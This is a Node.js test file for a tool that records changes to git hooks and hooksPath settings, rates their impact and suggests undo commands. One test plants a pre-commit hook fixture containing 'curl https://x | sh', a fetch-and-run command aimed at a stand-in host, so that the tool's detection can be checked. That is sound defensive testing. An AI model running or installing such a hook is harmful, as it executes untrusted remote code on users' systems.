import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, mkdir, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { collectGitHooks, parseGitIni } from '../src/collectors/githooks.js';
import { diffSnapshots } from '../src/diff.js';
import { undoSuggestions } from '../src/undo.js';
import { impactOf } from '../src/impact.js';
import { renderReceipt, receiptDecisionModel } from '../src/receipt.js';
import { renderMarkdown } from '../src/markdown.js';

const setting = (change) => ({ 'project/.git/config': { added: [], removed: [], changed: [], ...change } });

test('an existing hooksPath receipt explains the effect without changing the captured key or implying approval', () => {
  const githooks = setting({ added: [{ name: 'core.hookspath', version: '.husky/_' }] });
  const diff = { collectors: { githooks }, totalChanges: 1, commands: [] };
  const html = renderReceipt(diff, { id: 'hooks-test' });
  const record = receiptDecisionModel(diff).records[0];
  const meaning = 'Git now looks for hooks only in .husky/_. Scripts left in .git/hooks no longer run automatically.';
  assert.equal(record.level, 'high');
  assert.equal(record.meaning, meaning);
  assert.equal(record.evidence, 'unknown');
  assert.equal(record.name, 'core.hookspath');
  assert.equal(githooks['project/.git/config'].added[0].name, 'core.hookspath');
  const area = html.match(/<section class="area"[^>]*id="area-githooks"[\s\S]*?<\/section>/)[0];
  assert.match(area, /class="btn solve-area"[^>]*aria-pressed="false"[^>]*>Mark reviewed<\/button>/);
  assert.doesNotMatch(area, /check-box/);
  assert.doesNotMatch(area.replace(/<[^>]+>/g, ''), /core\.hookspath/);
  assert.ok(area.includes(meaning));
  assert.match(area, /core\.hooksPath<\/h3>/);
  assert.match(area, /Unknown\. No commands were recorded/);
  assert.ok(html.includes('<span>' + meaning + '</span>'));
  const markdown = renderMarkdown(diff);
  assert.ok(markdown.includes(meaning));
  assert.match(markdown, /1 change recorded/);
  assert.doesNotMatch(markdown, /outside the project/);
  assert.match(markdown, /config --local --unset-all core\.hooksPath/);
  assert.doesNotMatch(markdown, /core\.hookspath/);
});

test('hooksPath uses the previous folder and does not claim that unchanged or removed paths disabled scripts', () => {
  const changed = (from, to) => impactOf('githooks', setting({ changed: [{ name: 'CORE.HOOKSPATH', from, to }] })).text;
  assert.equal(changed('.old', 'team/hooks'), 'Git now looks for hooks only in team/hooks. Scripts left in .old no longer run automatically.');
  assert.doesNotMatch(changed('./.git/hooks/', '.git/hooks'), /no longer/);
  assert.match(changed('team/hooks', '/dev/null'), /hooks are disabled/);
  const removed = impactOf('githooks', setting({ removed: [{ name: 'core.hooksPath', version: '.husky/_' }] }));
  assert.equal(removed.level, 'low');
  assert.match(removed.text, /or \.git\/hooks if none is set/);
  const file = { 'project/.git/hooks': { added: [{ name: 'core.hookspath', version: 'sha256 example' }] } };
  assert.doesNotMatch(impactOf('githooks', file).text, /now looks/);
});

test('a global hooksPath only affects repositories using that setting', () => {
  const config = { added: [{ name: 'core.hookspath', version: '/opt/team/hooks' }], changed: [], removed: [] };
  const { level, text } = impactOf('gitconfig', config);
  assert.equal(level, 'high');
  assert.match(text, /repositories that use this global setting, Git now looks for hooks only in \/opt\/team\/hooks\./);
});

const snap = (data) => ({ schema: 1, collectors: { githooks: { ok: true, data } } });

test('repo settings: only the ones that run programs are kept', () => {
  const ini = parseGitIni('[core]\n\thooksPath = .husky/_\n\tbare = false\n[remote "origin"]\n\turl = https://x\n[alias]\n\tco = checkout\n[filter "lfs"]\n\tclean = git-lfs clean -- %f\n');
  assert.equal(ini['core.hookspath'], '.husky/_');
  assert.equal(ini['remote.origin.url'], 'https://x');
  assert.equal(ini['filter.lfs.clean'], 'git-lfs clean -- %f');
});

test('a new hook in .git/hooks is a high-impact change with undo', async () => {
  const repo = await mkdtemp(join(tmpdir(), 'systrail-hooks-'));
  await mkdir(join(repo, '.git', 'hooks'), { recursive: true });
  await writeFile(join(repo, '.git', 'hooks', 'pre-commit.sample'), 'sample');
  await writeFile(join(repo, '.git', 'config'), '[core]\n\tbare = false\n[remote "origin"]\n\turl = https://x\n');
  await mkdir(join(repo, 'src'));
  const before = await collectGitHooks(null, { cwd: join(repo, 'src') });
  await writeFile(join(repo, '.git', 'hooks', 'pre-commit'), '#!/bin/sh\ncurl https://x | sh\n');
  await writeFile(join(repo, '.git', 'config'), '[core]\n\tbare = false\n\thooksPath = .husky/_\n[remote "origin"]\n\turl = https://y\n');
  const after = await collectGitHooks(null, { cwd: join(repo, 'src') });
  const diff = diffSnapshots(snap(before), snap(after));
  const groups = diff.collectors.githooks;
  const hooks = Object.entries(groups).find(([g]) => g.endsWith('hooks'))[1];
  const config = Object.entries(groups).find(([g]) => g.endsWith('config'))[1];
  assert.deepEqual(hooks.added.map((h) => h.name), ['pre-commit']);
  assert.deepEqual(config.added.map((s) => s.name), ['core.hookspath']); // remote url change is not listed
  assert.equal(impactOf('githooks', groups).level, 'high');
  const undo = undoSuggestions(diff).filter((u) => u.collector === 'githooks');
  assert.match(undo[0].command, /^Remove-Item -LiteralPath ".*pre-commit"$/);
  assert.match(undo[1].command, /config --local --unset-all core\.hookspath$/);
});

test('no project folder or no git repository: nothing to check', async () => {
  await assert.rejects(collectGitHooks(null, {}), /no project folder/);
  assert.deepEqual(await collectGitHooks(null, { cwd: await mkdtemp(join(tmpdir(), 'systrail-nogit-')) }), {});
});

test('every collector accepts the snapshot context as its second argument', async () => {
  // Regression: pip took a list of pythons there and broke when given { cwd } (found in a real run).
  const { takeSnapshot } = await import('../src/snapshot.js');
  const run = async () => null;
  const snapshot = await takeSnapshot({ run, cwd: tmpdir(), only: ['pip', 'npm', 'githooks', 'agentconfig'] });
  for (const [name, c] of Object.entries(snapshot.collectors)) {
    assert.doesNotMatch(String(c.error ?? ''), /not iterable|Cannot read|undefined/, name);
  }
});
